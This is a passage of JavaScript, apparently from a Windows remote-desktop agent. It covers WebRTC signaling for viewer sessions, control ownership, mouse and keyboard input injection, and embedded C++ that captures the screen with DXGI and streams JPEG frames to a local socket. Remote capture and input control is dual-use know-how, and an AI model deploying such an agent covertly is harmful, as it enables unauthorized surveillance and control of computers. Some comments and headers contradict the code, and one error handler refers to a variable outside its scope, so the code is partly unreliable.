    if (!initialized) {
        logError('[JOIN] WebRTC initialization failed: ' + sessionId);
        return;
    }

    log('[JOIN] WebRTC initialization completed: ' + sessionId);
    return;
}

        // =========================================
        // 2. ADMINISTRATOR SDP ANSWER
       // =========================================
// 2. VIEWER SDP ANSWER
// =========================================

if (data.type === 'answer') {
    if (!data.sessionId) {
        logError('[SIGNAL] Answer rejected: missing sessionId.');
        return;
    }

    const result = await handleWebRTCSignaling(data);

    if (!result) {
        logError('[SIGNAL] Answer processing failed for ' + data.sessionId);
    }

    return;
}


// =========================================
// 3. VIEWER ICE CANDIDATE
// =========================================

if (
    data.type === 'ice_candidate' ||
    data.type === 'candidate'
) {
    if (!data.sessionId) {
        logError('[SIGNAL] ICE candidate rejected: missing sessionId.');
        return;
    }

    const candidateMessage = {
        ...data,
        type: 'ice_candidate',
        candidate: data.candidate || data.iceCandidate
    };

    const result = await handleWebRTCSignaling(candidateMessage);

    if (!result) {
        logError(
            '[SIGNAL] ICE candidate processing failed for ' +
            data.sessionId
        );
    }

    return;
}


        // =========================================
        // 4. ADMINISTRATOR LEAVING
        // =========================================
// =========================================
// 4. INDIVIDUAL VIEWER LEAVING
// =========================================

if (
    data.type === 'leave' ||
    data.type === 'leave_session'
) {
    const sessionId = data.sessionId;

    if (!sessionId) {
        logError('[LEAVE] Rejected: missing sessionId.');
        return;
    }

    log('[LEAVE] Viewer leaving: ' + sessionId);

    if (controllerSessionId === sessionId) {
        controllerSessionId = null;

        try {
            desktopCaptureProcess?.stdin.write('RELEASE_ALL\n');
        } catch (error) {
            logError('[INPUT] Could not release held input:', error);
        }
    }

    closeWebRTCPeer('viewer_leave', sessionId);

    log('[LEAVE] Viewer connection closed: ' + sessionId);

    return;
}


// =========================================
// 5. CONTROL OWNERSHIP UPDATE
// =========================================

if (data.type === 'control_changed') {
    controllerSessionId = data.controllerSessionId || null;

    log('[CONTROL] Controller changed: ' + (controllerSessionId || 'NONE'));

    if (!controllerSessionId) {
        try {
            desktopCaptureProcess?.stdin.write('RELEASE_ALL\n');
        } catch (error) {
            logError('[INPUT] Failed to release held input:', error);
        }
    }

    return;
}


        // =========================================
        // 5. OTHER MESSAGES
        // =========================================

        log('[WS] Unhandled message type: ' + data.type);

    } catch (err) {

        logError('[WS] Message processing error:', err);

    }

});

}



// =============================================
// SAFE WEBSOCKET TRANSMISSION
// =============================================

function safeSend(msg) {

    if (
        !ws ||
        ws.readyState !== WebSocket.OPEN
    ) {

        log('[WS] Cannot send: WebSocket is not open.');

        return false;
    }

    try {

        ws.send(msg, (err) => {

            if (err) {

                logError('[WS] Transmission error', err);

            } else {

                log('[WS] Message written to WebSocket transport.');
            }
        });

        return true;

    } catch (err) {

        logError('[WS] Send operation failed', err);

        return false;
    }
}


// =============================================
// WEBRTC PEER CONNECTION MANAGEMENT
// =============================================



function closeWebRTCPeer(reason = 'unspecified', sessionId = null) {
    const id = String(sessionId || '');
    const viewer = viewerPeers.get(id);

    if (!id || !viewer) {
        log('[WEBRTC] No matching viewer peer to close:', {
            reason,
            sessionId: id
        });
        return false;
    }

    const pc = viewer.pc;
    const dc = viewer.channel;

    log('[WEBRTC FORENSICS] VIEWER PEER CLEANUP REQUESTED: ' +
        JSON.stringify({
            event: 'LOCAL_VIEWER_PEER_CLEANUP_REQUESTED',
            reason,
            sessionId: id,
            timestamp: new Date().toISOString(),
            channelState: dc?.readyState || 'none',
            peerState: pc?.connectionState || 'none',
            iceState: pc?.iceConnectionState || 'none',
            signalingState: pc?.signalingState || 'none'
        })
    );

    try {
        if (dc && dc.readyState !== 'closed') {
            dc.close();
        }
    } catch (error) {
        logError('[WEBRTC] Viewer DataChannel close failed:', error);
    }

    try {
        if (pc) {
            pc.close();
        }
    } catch (error) {
        logError('[WEBRTC] Viewer PeerConnection close failed:', error);
    }

    viewerPeers.delete(id);

    // Maintain legacy references only if they point to this peer.
    if (nativePeerId === pc) {
        nativePeerId = null;
        dataChannel = null;
        dataChannelReady = false;
        peerConnectionReady = false;
        adminConnected = false;
    }

    log('[WEBRTC] Viewer peer closed:', id);

    return true;
}



async function initializeWebRTCPeer(sessionId) {
    sessionId = String(sessionId || '');

    if (!sessionId) {
        logError('[WEBRTC] Cannot initialize peer without sessionId.');
        return false;
    }
        if (!wrtc) {
        logError('[WEBRTC] WRTC module not loaded.');
        return false;
    }

   const existingViewer = viewerPeers.get(sessionId);

if (existingViewer) {
    log(`[WEBRTC] Replacing existing peer for session ${sessionId}`);
    closeWebRTCPeer('reinitialize_existing_peer', sessionId);
}

    try {
        // Reset connection flags.
      

        // Create peer connection.
        const pc = new wrtc.RTCPeerConnection(ICE_CONFIGURATION);
        nativePeerId = pc;

        log('[WEBRTC] PeerConnection created.');

        // Create desktop streaming data channel.
        const dc = pc.createDataChannel('desktop_stream', {
            ordered: true
        });

        dataChannel = dc;

        log('[WEBRTC] Data Channel created and attached.');

        const viewer = {
    sessionId,
    pc,
    channel: dc,
    pendingIceCandidates: [],
    dataChannelReady: false,
    adminConnected: false,
    peerConnectionReady: false

};

viewerPeers.set(sessionId, viewer);
// ==========================================
// DATA CHANNEL FORENSICS
// ==========================================

const dcDiagnostics = {
    createdAt: Date.now(),
    openedAt: null,
    localChannelClose: null,
    localPeerClose: null,
    statsRequested: false
};

function getDataChannelSnapshot(eventName, extra = {}) {

    const now = Date.now();

    return {
        event: eventName,

        timestamp: new Date(now).toISOString(),

        elapsedSinceCreationMs:
            now - dcDiagnostics.createdAt,

        elapsedSinceOpenMs:
            dcDiagnostics.openedAt === null
                ? null
                : now - dcDiagnostics.openedAt,

        channel: {
            label: dc.label,
            id: dc.id,
            state: dc.readyState,
            protocol: dc.protocol,
            ordered: dc.ordered,
            negotiated: dc.negotiated,
            maxRetransmits: dc.maxRetransmits,
            maxPacketLifeTime: dc.maxPacketLifeTime,
            bufferedAmount: dc.bufferedAmount
        },

        peer: {
            connectionState: pc.connectionState,
            iceConnectionState: pc.iceConnectionState,
            signalingState: pc.signalingState,
            iceGatheringState: pc.iceGatheringState,

            sctpTransportState:
                pc.sctp?.transport?.state || 'unavailable',

            sctpMaxMessageSize:
                pc.sctp?.maxMessageSize ?? null
        },

        desktop: {
    sessionId,
    viewerIsCurrent: viewerPeers.get(sessionId) === viewer,
    viewerDataChannelReady: viewer.dataChannelReady,
    viewerPeerConnectionReady: viewer.peerConnectionReady,
    viewerAdminConnected: viewer.adminConnected,
    legacyNativePeerIsCurrent: nativePeerId === pc,
    legacyDataChannelIsCurrent: dataChannel === dc,
    websocketConnected: isConnected
},

        localCloseCalls: {
            dataChannel: dcDiagnostics.localChannelClose,
            peerConnection: dcDiagnostics.localPeerClose
        },

        ...extra
    };
}

function logDataChannelSnapshot(eventName, extra = {}) {

    const details = getDataChannelSnapshot(
        eventName,
        extra
    );

    log(
        '[WEBRTC FORENSICS] ' +
        JSON.stringify(details)
    );

    return details;
}


// ==========================================
// INTERCEPT LOCAL DATACHANNEL CLOSE
// ==========================================

try {

    const originalDcClose = dc.close.bind(dc);

    dc.close = (...args) => {

        dcDiagnostics.localChannelClose = {
            timestamp: new Date().toISOString(),

            callStack: new Error(
                'Local dc.close() invocation'
            ).stack
        };

        logDataChannelSnapshot(
            'LOCAL_DATACHANNEL_CLOSE_CALLED',
            dcDiagnostics.localChannelClose
        );

        return originalDcClose(...args);
    };

    log('[WEBRTC FORENSICS] DataChannel close interception installed.');

} catch (error) {

    logError(
        '[WEBRTC FORENSICS] Could not intercept DataChannel.close:',
        error
    );
}


// ==========================================
// INTERCEPT LOCAL PEER CONNECTION CLOSE
// ==========================================

try {

    const originalPcClose = pc.close.bind(pc);

    pc.close = (...args) => {

        dcDiagnostics.localPeerClose = {
            timestamp: new Date().toISOString(),

            callStack: new Error(
                'Local pc.close() invocation'
            ).stack
        };

        logDataChannelSnapshot(
            'LOCAL_PEER_CONNECTION_CLOSE_CALLED',
            dcDiagnostics.localPeerClose
        );

        return originalPcClose(...args);
    };

    log('[WEBRTC FORENSICS] Peer close interception installed.');

} catch (error) {

    logError(
        '[WEBRTC FORENSICS] Could not intercept PeerConnection.close:',
        error
    );
}


// ==========================================
// COLLECT WEBRTC TRANSPORT STATISTICS
// ==========================================

function collectCloseStatistics() {

    if (dcDiagnostics.statsRequested) return;

    dcDiagnostics.statsRequested = true;

    if (typeof pc.getStats !== 'function') {
        log('[WEBRTC FORENSICS] getStats is unavailable.');
        return;
    }

    try {

        Promise.resolve(pc.getStats()).then(report => {

            const selectedStats = [];

            if (report && typeof report.forEach === 'function') {

                report.forEach(stat => {

                    const relevant =
                        stat.type === 'transport' ||
                        stat.type === 'data-channel' ||
                        (
                            stat.type === 'candidate-pair' &&
                            (
                                stat.selected === true ||
                                stat.nominated === true ||
                                stat.state === 'succeeded'
                            )
                        );

                    if (!relevant) return;

                    const item = {};

                    const fields = [
                        'id',
                        'type',
                        'state',
                        'selected',
                        'nominated',
                        'bytesSent',
                        'bytesReceived',
                        'messagesSent',
                        'messagesReceived',
                        'localCandidateId',
                        'remoteCandidateId',
                        'currentRoundTripTime',
                        'availableOutgoingBitrate'
                    ];

                    for (const field of fields) {
                        if (stat[field] !== undefined) {
                            item[field] = stat[field];
                        }
                    }

                    selectedStats.push(item);
                });
            }

            log(
                '[WEBRTC FORENSICS] CLOSE_GETSTATS: ' +
                JSON.stringify({
                    timestamp: new Date().toISOString(),
                    stats: selectedStats
                })
            );

        }).catch(error => {

            logError(
                '[WEBRTC FORENSICS] getStats failed:',
                error
            );

        });

    } catch (error) {

        logError(
            '[WEBRTC FORENSICS] getStats exception:',
            error
        );
    }
}


// ==========================================
// DATA CHANNEL OPEN
// ==========================================

dc.onopen = () => {

    dcDiagnostics.openedAt = Date.now();

viewer.dataChannelReady = true;
viewer.adminConnected = true;
viewer.peerConnectionReady = true;

    log('[WEBRTC] Data Channel opened successfully!');
    log('[WEBRTC] Administrator connected.');

    logDataChannelSnapshot('DATA_CHANNEL_OPEN');
};


// ==========================================
// DATA CHANNEL CLOSE
// ==========================================

dc.onclose = (event) => {
viewer.dataChannelReady = false;
viewer.adminConnected = false;
viewer.peerConnectionReady = false;

    let assessment =
        'NO_LOCAL_CLOSE_METHOD_CALL_OBSERVED';

    if (dcDiagnostics.localChannelClose) {

        assessment = 'LOCAL_DATACHANNEL_CLOSE_CALL';

    } else if (dcDiagnostics.localPeerClose) {

        assessment = 'LOCAL_PEER_CONNECTION_CLOSE_CALL';
    }

    logDataChannelSnapshot(
        'DATA_CHANNEL_CLOSED',
        {
            assessment,

            closeReason: null,
            closeCode: null,

            explanation:
                'RTCDataChannel close event does not expose a remote close reason or code.',

            closeEventType: event?.type || null,

            localChannelCloseDetected:
                !!dcDiagnostics.localChannelClose,

            localPeerCloseDetected:
                !!dcDiagnostics.localPeerClose
        }
    );

    

    collectCloseStatistics();

    log('[WEBRTC] Data Channel closed.');
};


// ==========================================
// DATA CHANNEL ERROR
// ==========================================

dc.onerror = (event) => {

    const errorDetails = {
        eventType: event?.type || null,
        message: event?.message || null,
        errorDetail: event?.error?.errorDetail || null,
        sctpCauseCode: event?.error?.sctpCauseCode || null,
        errorMessage: event?.error?.message || null
    };

    logDataChannelSnapshot(
        'DATA_CHANNEL_ERROR',
        errorDetails
    );

    logError(
        '[WEBRTC] Data Channel error:',
        errorDetails
    );
};

        

dc.onmessage = (event) => {
    try {
        if (typeof event.data !== 'string') return;

        const msg = JSON.parse(event.data);

        if (msg.type === 'ping') {
            dc.send(JSON.stringify({
                type: 'pong',
                id: myId
            }));
            return;
        }

        if (msg.type === 'stop_capture') {
            log('[WEBRTC] Stop capture command received.');
            return;
        }

        if (msg.type !== 'input') {
            log('[WEBRTC] Unknown control message: ' + msg.type);
            return;
        }

        // Verify this DataChannel belongs to the current viewer.
        const viewer = viewerPeers.get(sessionId);

        if (
            !viewer ||
            viewer.channel !== dc ||
            controllerSessionId !== sessionId
        ) {
            log('[INPUT] Rejected: viewer does not own control.');
            return;
        }

        if (
            !desktopCaptureProcess ||
            desktopCaptureProcess.killed ||
            !desktopCaptureProcess.stdin ||
            !desktopCaptureProcess.stdin.writable
        ) {
            logError('[INPUT] Native input process is unavailable.');
            return;
        }

        let command = null;

        switch (msg.action) {
            case 'mouse_move': {
                const x = Number(msg.x);
                const y = Number(msg.y);

                if (
                    !Number.isInteger(x) ||
                    !Number.isInteger(y) ||
                    x < 0 || y < 0 ||
                    x > 100000 || y > 100000
                ) return;

                command = `MOUSE_MOVE|${x}|${y}\n`;
                break;
            }

            case 'mouse_down':
            case 'mouse_up': {
                const button = msg.button;

                if (!['left', 'right', 'middle'].includes(button)) return;

                command =
                    `${msg.action === 'mouse_down' ? 'MOUSE_DOWN' : 'MOUSE_UP'}|${button}\n`;
                break;
            }

            case 'key_down':
            case 'key_up': {
                const vk = Number(msg.vk);

                if (!Number.isInteger(vk) || vk < 1 || vk > 255) return;

                command =
                    `${msg.action === 'key_down' ? 'KEY_DOWN' : 'KEY_UP'}|${vk}\n`;
                break;
            }

            case 'mouse_wheel': {
                const delta = Number(msg.delta);

                if (!Number.isFinite(delta)) return;

                command = `MOUSE_WHEEL|${Math.max(-1200, Math.min(1200, Math.round(delta)))}\n`;
                break;
            }

            case 'release_all':
                command = 'RELEASE_ALL\n';
                break;

            default:
                log('[INPUT] Rejected unknown action: ' + msg.action);
                return;
        }

        desktopCaptureProcess.stdin.write(command);

    } catch (error) {
        logError('[INPUT] DataChannel input error:', error);
    }
};



        // PEER CONNECTION STATE.
        pc.onconnectionstatechange = () => {
           if (viewerPeers.get(sessionId) !== viewer) return;

            const state = pc.connectionState;

            log('[WEBRTC] Connection State: ' + state);
            logDataChannelSnapshot('PEER_CONNECTION_STATE_CHANGED');

            if (state === 'connected') {
                viewer.adminConnected = true;
viewer.peerConnectionReady = true;
            } else if (
                state === 'disconnected' ||
                state === 'failed' ||
                state === 'closed'
            ) {
                viewer.adminConnected = false;
viewer.peerConnectionReady = false;
            }
        };

        // ICE CONNECTION STATE.
        pc.oniceconnectionstatechange = () => {
            if (viewerPeers.get(sessionId) !== viewer) return;

            const state = pc.iceConnectionState;

            log('[WEBRTC] ICE Connection State: ' + state);
            logDataChannelSnapshot('ICE_CONNECTION_STATE_CHANGED');

            if (state === 'connected' || state === 'completed') {
                viewer.adminConnected = true;
viewer.peerConnectionReady = true;

                log('[WEBRTC] Connected to Administrator.');
            } else if (
                state === 'disconnected' ||
                state === 'failed' ||
                state === 'closed'
            ) {
                viewer.adminConnected = false;
viewer.peerConnectionReady = false;
            }
        };

        pc.onsignalingstatechange = () => {

    if (viewerPeers.get(sessionId) !== viewer) return;

    logDataChannelSnapshot('SIGNALING_STATE_CHANGED');
};

        // ICE GATHERING STATE.
        pc.onicegatheringstatechange = () => {
            if (viewerPeers.get(sessionId) !== viewer) return;

            log(
                '[WEBRTC] ICE Gathering State: ' +
                pc.iceGatheringState
            );
        };

        // SEND LOCAL ICE CANDIDATES TO SERVER.
        pc.onicecandidate = (event) => {
           if (viewerPeers.get(sessionId) !== viewer) return;

            if (event.candidate) {
                const sent = safeSend(JSON.stringify({
                     type: 'ice_candidate',
    candidate: event.candidate,
    id: myId,
    sessionId
                }));

                if (sent === false) {
                    logError('[WEBRTC] Failed to send ICE candidate.');
                }
            } else {
                log('[WEBRTC] Local ICE gathering completed.');
            }
        };

        // CREATE SDP OFFER.
        const offer = await pc.createOffer();

       if (viewerPeers.get(sessionId) !== viewer) {
    log('[WEBRTC] Offer cancelled: viewer session is no longer active: ' + sessionId);
    return false;
}

        await pc.setLocalDescription(offer);

       if (viewerPeers.get(sessionId) !== viewer) {
    log('[WEBRTC] Offer cancelled: viewer session is no longer active: ' + sessionId);
    return false;
}

        // Send offer to signaling server.
        const sent = safeSend(JSON.stringify({
            type: 'offer',
    sdp: pc.localDescription,
    id: myId,
    sessionId
        }));

        if (sent === false) {
            logError('[WEBRTC] Failed to send SDP offer.');
            return false;
        }

        log('[WEBRTC] SDP Offer sent successfully.');
        log('[WEBRTC] Waiting for Administrator SDP Answer.');

        return true;

    } catch (error) {
        logError(
            '[WEBRTC] Failed to initialize peer:',
            error
        );

        viewer.dataChannelReady = false;
        

        viewer.adminConnected = false;
viewer.peerConnectionReady = false;

        return false;
    }
}


// ======================================================
// HANDLE ANSWERS AND REMOTE ICE CANDIDATES
// ======================================================

async function handleWebRTCSignaling(msg) {
    const sessionId = String(msg.sessionId || '');
    const viewer = viewerPeers.get(sessionId);

    if (!sessionId || !viewer || !viewer.pc) {
        logError(
            '[WEBRTC] Signaling rejected: viewer session not found: ' +
            sessionId
        );
        return false;
    }

    const pc = viewer.pc;

    try {
        if (msg.type === 'answer') {
            const answer = msg.sdp || msg.answer;

            if (!answer) {
                logError(
                    '[WEBRTC] Administrator answer has no SDP: ' +
                    sessionId
                );
                return false;
            }

            if (pc.signalingState !== 'have-local-offer') {
                logError(
                    '[WEBRTC] Unexpected answer for ' +
                    sessionId +
                    '. Signaling state: ' +
                    pc.signalingState
                );
                return false;
            }

            await pc.setRemoteDescription(
                new wrtc.RTCSessionDescription(answer)
            );

            log(
                '[WEBRTC] SDP answer applied for viewer: ' +
                sessionId
            );

            const queuedCandidates =
                viewer.pendingIceCandidates.splice(
                    0,
                    viewer.pendingIceCandidates.length
                );

            for (const candidate of queuedCandidates) {
                if (viewerPeers.get(sessionId) !== viewer) {
                    return false;
                }

                await pc.addIceCandidate(
                    new wrtc.RTCIceCandidate(candidate)
                );
            }

            log(
                '[WEBRTC] Queued ICE candidates processed for: ' +
                sessionId
            );

            return true;
        }

        if (msg.type === 'ice_candidate') {
            const candidate = msg.candidate;

            if (!candidate) {
                return true;
            }

            if (!pc.remoteDescription) {
                viewer.pendingIceCandidates.push(candidate);

                log(
                    '[WEBRTC] Remote ICE queued for viewer: ' +
                    sessionId
                );

                return true;
            }

            await pc.addIceCandidate(
                new wrtc.RTCIceCandidate(candidate)
            );

            log(
                '[WEBRTC] Remote ICE added for viewer: ' +
                sessionId
            );

            return true;
        }

        return false;

    } catch (error) {
        logError(
            '[WEBRTC] Signaling error for viewer ' + sessionId + ':',
            error
        );

        return false;
    }
}

async function handleWebRTCAnswer(data) {
    const sessionId = String(data.sessionId || '');

    if (!sessionId) {
        logError('[WEBRTC] Legacy answer rejected: missing sessionId.');
        return false;
    }

    return handleWebRTCSignaling({
        ...data,
        type: 'answer',
        sessionId
    });
}
function startMonitoring() {

    if (monitoringTimer) {
        return;
    }

    monitoringTimer = setInterval(() => {

        if (!isConnected || !ws || ws.readyState !== WebSocket.OPEN) {
            return;
        }

        const viewers = Array.from(viewerPeers.values());

        const dataChannelReady = viewers.some(
            viewer => viewer.channel &&
                      viewer.channel.readyState === 'open'
        );

        const peerConnectionReady = viewers.some(
            viewer => viewer.pc &&
                      viewer.pc.connectionState === 'connected'
        );

        const adminConnected = viewers.some(
            viewer => viewer.adminConnected === true
        );

        safeSend(JSON.stringify({
            type: 'heartbeat',
            dataChannelReady,
            peerConnectionReady,
            adminConnected,
            activeViewerSessions: viewerPeers.size,
            id: myId
        }));

    }, 30000);
}

// ============================================================
// NATIVE DESKTOP CAPTURE AGENT (DXGI + libwebrtc)
// ============================================================
// This replaces the old browser-based screen sharing entirely.
// It captures the Windows desktop via DXGI Desktop Duplication API,
// encodes with Media Foundation H.264, and sends via native WebRTC.

let desktopCaptureProcess = null;



// Embedded C++ Source Code for the Native Capture Agent
const CAPTURE_AGENT_CPP_SOURCE = String.raw`



#define WIN32_LEAN_AND_MEAN

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <oleauto.h>
#include <d3d11.h>
#include <dxgi.h>
#include <dxgi1_2.h>
#include <wrl/client.h>
#include <wincodec.h>
#include <objidl.h>
#include <ole2.h>

#include <thread>
#include <sstream>
#include <set>


#include <iostream>
#include <string>
#include <vector>
#include <thread>
#include <chrono>
#include <iomanip>
#include <cstring>
#include <cstdint>

#pragma comment(lib, "d3d11.lib")
#pragma comment(lib, "dxgi.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "windowscodecs.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

using Microsoft::WRL::ComPtr;

static constexpr const char* FRAME_HOST = "127.0.0.1";
static constexpr unsigned short FRAME_PORT = 4174;
static constexpr unsigned int MAX_FPS_INTERVAL_MS = 66;
static constexpr float JPEG_QUALITY = 0.70f;

struct CursorData {
    LONG x = 0;
    LONG y = 0;
    bool visible = false;
};

static SOCKET frameSocket = INVALID_SOCKET;
static auto lastConnectAttempt =
    std::chrono::steady_clock::time_point{};

static std::string createJsonCursor(
    LONG x,
    LONG y,
    bool visible
) {
    return
        "{\"type\":\"cursor\",\"x\":" +
        std::to_string(x) +
        ",\"y\":" +
        std::to_string(y) +
        ",\"visible\":" +
        (visible ? "true" : "false") +
        "}";
}

static void closeFrameSocket() {
    if (frameSocket != INVALID_SOCKET) {
        closesocket(frameSocket);
        frameSocket = INVALID_SOCKET;
    }
}

static bool connectFrameSocket() {

    if (frameSocket != INVALID_SOCKET)
        return true;

    auto now = std::chrono::steady_clock::now();

    if (lastConnectAttempt.time_since_epoch().count() != 0 &&
        now - lastConnectAttempt < std::chrono::seconds(1)) {
        return false;
    }

    lastConnectAttempt = now;

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

    if (sock == INVALID_SOCKET)
        return false;

    sockaddr_in address = {};
    address.sin_family = AF_INET;
    address.sin_port = htons(FRAME_PORT);

    if (inet_pton(AF_INET, FRAME_HOST, &address.sin_addr) != 1) {
        closesocket(sock);
        return false;
    }

    if (connect(
        sock,
        reinterpret_cast<sockaddr*>(&address),
        sizeof(address)
    ) == SOCKET_ERROR) {

        closesocket(sock);
        return false;
    }

    BOOL noDelay = TRUE;

    setsockopt(
        sock,
        IPPROTO_TCP,
        TCP_NODELAY,
        reinterpret_cast<const char*>(&noDelay),
        sizeof(noDelay)
    );

    frameSocket = sock;

    std::cerr
        << "[FRAME] Connected to Node frame receiver at "
        << FRAME_HOST << ":" << FRAME_PORT
        << std::endl;

    return true;
}

static bool sendAll(
    SOCKET sock,
    const unsigned char* data,
    size_t length
) {
    size_t sent = 0;

    while (sent < length) {

        int chunk = static_cast<int>(
            (length - sent) > 1024 * 1024
                ? 1024 * 1024
                : length - sent
        );

        int result = send(
            sock,
            reinterpret_cast<const char*>(data + sent),
            chunk,
            0
        );

        if (result == SOCKET_ERROR || result == 0)
            return false;

        sent += static_cast<size_t>(result);
    }

    return true;
}

// Protocol:
// 4-byte unsigned frame length in network byte order,
// followed by exactly that many JPEG bytes.
static bool sendJpegFrame(
    const std::vector<unsigned char>& jpeg
) {
    if (jpeg.empty() || jpeg.size() > 20 * 1024 * 1024)
        return false;

    if (!connectFrameSocket())
        return false;

    uint32_t frameLength = htonl(
        static_cast<uint32_t>(jpeg.size())
    );

    if (!sendAll(
        frameSocket,
        reinterpret_cast<const unsigned char*>(&frameLength),
        sizeof(frameLength)
    )) {
        closeFrameSocket();
        return false;
    }

    if (!sendAll(
        frameSocket,
        jpeg.data(),
        jpeg.size()
    )) {
        closeFrameSocket();
        return false;
    }

    return true;
}

static bool encodeJpeg(
    IWICImagingFactory* factory,
    UINT width,
    UINT height,
    const std::vector<unsigned char>& bgra,
    std::vector<unsigned char>& jpeg,
    float jpegQuality
)
 {
    if (!factory || bgra.empty() || width == 0 || height == 0)
        return false;

    const size_t expectedSize =
        static_cast<size_t>(width) * height * 4;

    if (bgra.size() < expectedSize)
        return false;

    ComPtr<IWICBitmap> bitmap;

    HRESULT hr = factory->CreateBitmapFromMemory(
        width,
        height,
        GUID_WICPixelFormat32bppBGRA,
        width * 4,
        static_cast<UINT>(bgra.size()),
        const_cast<BYTE*>(bgra.data()),
        bitmap.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    ComPtr<IWICFormatConverter> converter;

    hr = factory->CreateFormatConverter(
        converter.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    hr = converter->Initialize(
        bitmap.Get(),
        GUID_WICPixelFormat24bppBGR,
        WICBitmapDitherTypeNone,
        nullptr,
        0.0,
        WICBitmapPaletteTypeCustom
    );

    if (FAILED(hr))
        return false;

    ComPtr<IStream> stream;

    hr = CreateStreamOnHGlobal(
        nullptr,
        TRUE,
        stream.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    ComPtr<IWICBitmapEncoder> encoder;

    hr = factory->CreateEncoder(
        GUID_ContainerFormatJpeg,
        nullptr,
        encoder.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    hr = encoder->Initialize(
        stream.Get(),
        WICBitmapEncoderNoCache
    );

    if (FAILED(hr))
        return false;

    ComPtr<IWICBitmapFrameEncode> frame;
    ComPtr<IPropertyBag2> properties;

    hr = encoder->CreateNewFrame(
        frame.GetAddressOf(),
        properties.GetAddressOf()
    );

    if (FAILED(hr))
        return false;

    if (properties) {

        PROPBAG2 option = {};
        option.pstrName = const_cast<LPOLESTR>(L"ImageQuality");

        VARIANT quality;
        VariantInit(&quality);

        quality.vt = VT_R4;
        quality.fltVal = jpegQuality;

        properties->Write(
            1,
            &option,
            &quality
        );

        VariantClear(&quality);
    }

    hr = frame->Initialize(properties.Get());

    if (FAILED(hr))
        return false;

    hr = frame->SetSize(width, height);

    if (FAILED(hr))
        return false;

    WICPixelFormatGUID pixelFormat =
        GUID_WICPixelFormat24bppBGR;

    hr = frame->SetPixelFormat(&pixelFormat);

    if (FAILED(hr))
        return false;

    if (pixelFormat != GUID_WICPixelFormat24bppBGR)
        return false;

    hr = frame->WriteSource(
        converter.Get(),
        nullptr
    );

    if (FAILED(hr))
        return false;

    hr = frame->Commit();

    if (FAILED(hr))
        return false;

    hr = encoder->Commit();

    if (FAILED(hr))
        return false;

    HGLOBAL memory = nullptr;

    hr = GetHGlobalFromStream(
        stream.Get(),
        &memory
    );

    if (FAILED(hr))
        return false;

  
// Get the actual logical size of the encoded JPEG stream.
// GlobalSize() reports allocated memory capacity, not necessarily
// the number of JPEG bytes written.

STATSTG streamStats = {};

hr = stream->Stat(
    &streamStats,
    STATFLAG_NONAME
);

if (FAILED(hr)) {
    std::cerr
        << "[JPEG] Failed to retrieve actual stream size: "
        << std::hex << hr << std::dec
        << std::endl;

    return false;
}

const ULONGLONG logicalSize64 =
    streamStats.cbSize.QuadPart;

const SIZE_T allocatedSize = GlobalSize(memory);

if (
    logicalSize64 == 0 ||
    logicalSize64 > 20ULL * 1024 * 1024 ||
    allocatedSize == 0 ||
    logicalSize64 > allocatedSize
) {
    std::cerr
        << "[JPEG] Invalid stream size. Logical: "
        << logicalSize64
        << ", allocated: "
        << allocatedSize
        << std::endl;

    return false;
}

const SIZE_T logicalSize =
    static_cast<SIZE_T>(logicalSize64);

// Report only the first five frames to avoid log flooding.
static unsigned int jpegSizeDiagnosticCount = 0;

if (jpegSizeDiagnosticCount < 5) {

    std::cerr
        << "[JPEG FORENSICS] Logical JPEG bytes: "
        << logicalSize
        << ", allocated bytes: "
        << allocatedSize
        << ", unused allocation: "
        << (allocatedSize - logicalSize)
        << std::endl;

    ++jpegSizeDiagnosticCount;
}

void* pointer = GlobalLock(memory);

if (!pointer)
    return false;

const unsigned char* begin =
    static_cast<const unsigned char*>(pointer);

jpeg.assign(begin, begin + logicalSize);

GlobalUnlock(memory);

return !jpeg.empty();

}

static bool findCaptureOutput(
    ComPtr<IDXGIAdapter1>& selectedAdapter,
    ComPtr<IDXGIOutput1>& selectedOutput
) {
    ComPtr<IDXGIFactory1> factory;

    HRESULT hr = CreateDXGIFactory1(
        __uuidof(IDXGIFactory1),
        reinterpret_cast<void**>(factory.GetAddressOf())
    );

    if (FAILED(hr)) {
        std::cerr << "[CAPTURE] CreateDXGIFactory1 failed: "
                  << std::hex << hr << std::endl;
        return false;
    }

    for (UINT adapterIndex = 0; ; ++adapterIndex) {

        ComPtr<IDXGIAdapter1> adapter;

        hr = factory->EnumAdapters1(
            adapterIndex,
            adapter.GetAddressOf()
        );

        if (hr == DXGI_ERROR_NOT_FOUND)
            break;

        if (FAILED(hr))
            continue;

        DXGI_ADAPTER_DESC1 adapterDesc = {};
        adapter->GetDesc1(&adapterDesc);

        if (adapterDesc.Flags & DXGI_ADAPTER_FLAG_SOFTWARE)
            continue;

        for (UINT outputIndex = 0; ; ++outputIndex) {

            ComPtr<IDXGIOutput> output;

            hr = adapter->EnumOutputs(
                outputIndex,
                output.GetAddressOf()
            );

            if (hr == DXGI_ERROR_NOT_FOUND)
                break;

            if (FAILED(hr))
                continue;

            DXGI_OUTPUT_DESC outputDesc = {};

            hr = output->GetDesc(&outputDesc);

            if (FAILED(hr) || !outputDesc.AttachedToDesktop)
                continue;

            ComPtr<IDXGIOutput1> output1;

            hr = output.As(&output1);

            if (FAILED(hr))
                continue;

            selectedAdapter = adapter;
            selectedOutput = output1;

            std::wcout
                << L"[CAPTURE] Selected monitor: "
                << outputDesc.DeviceName
                << std::endl;

            std::wcout
                << L"[CAPTURE] Adapter: "
                << adapterDesc.Description
                << std::endl;

            return true;
        }
    }

    std::cerr << "[CAPTURE] No attached desktop output found."
              << std::endl;

    return false;
}

static bool createCaptureDevice(
    IDXGIAdapter1* adapter,
    ComPtr<ID3D11Device>& device,
    ComPtr<ID3D11DeviceContext>& context
) {
    D3D_FEATURE_LEVEL featureLevels[] = {
        D3D_FEATURE_LEVEL_11_1,
        D3D_FEATURE_LEVEL_11_0,
        D3D_FEATURE_LEVEL_10_1,
        D3D_FEATURE_LEVEL_10_0
    };

    D3D_FEATURE_LEVEL selectedLevel;

    UINT flags = D3D11_CREATE_DEVICE_BGRA_SUPPORT;

    HRESULT hr = D3D11CreateDevice(
        adapter,
        D3D_DRIVER_TYPE_UNKNOWN,
        nullptr,
